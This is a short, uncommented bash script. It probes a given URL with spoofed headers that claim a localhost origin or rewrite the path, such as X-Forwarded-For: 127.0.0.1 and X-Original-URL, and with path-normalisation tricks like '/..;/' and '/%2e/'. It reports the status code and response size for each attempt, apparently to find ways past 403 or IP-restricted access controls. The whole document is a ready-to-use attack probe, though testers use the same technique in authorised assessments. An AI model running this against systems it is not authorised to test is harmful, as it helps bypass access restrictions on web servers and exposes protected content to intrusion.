#!/usr/bin/env bash
set -u; U=${1:?url}
for h in "X-Forwarded-For: 127.0.0.1" "X-Client-IP: 127.0.0.1" "X-Real-IP: 127.0.0.1" "X-Original-URL: /" "X-Rewrite-URL: /" "X-Forwarded-Host: localhost" "X-Forwarded-Proto: http"; do
  printf '%-28s %s\n' "$h" "$(curl -sk -m 15 -H "$h" -o /dev/null -w '%{http_code}/%{size_download}' "$U")"
done
for p in "/" "/./" "//" "/%2e/" "/..;/" "/?%2e" "/#/../"; do
  printf '%-28s %s\n' "path $p" "$(curl -sk -m 15 -o /dev/null -w '%{http_code}/%{size_download}' "${U}${p}")"
done
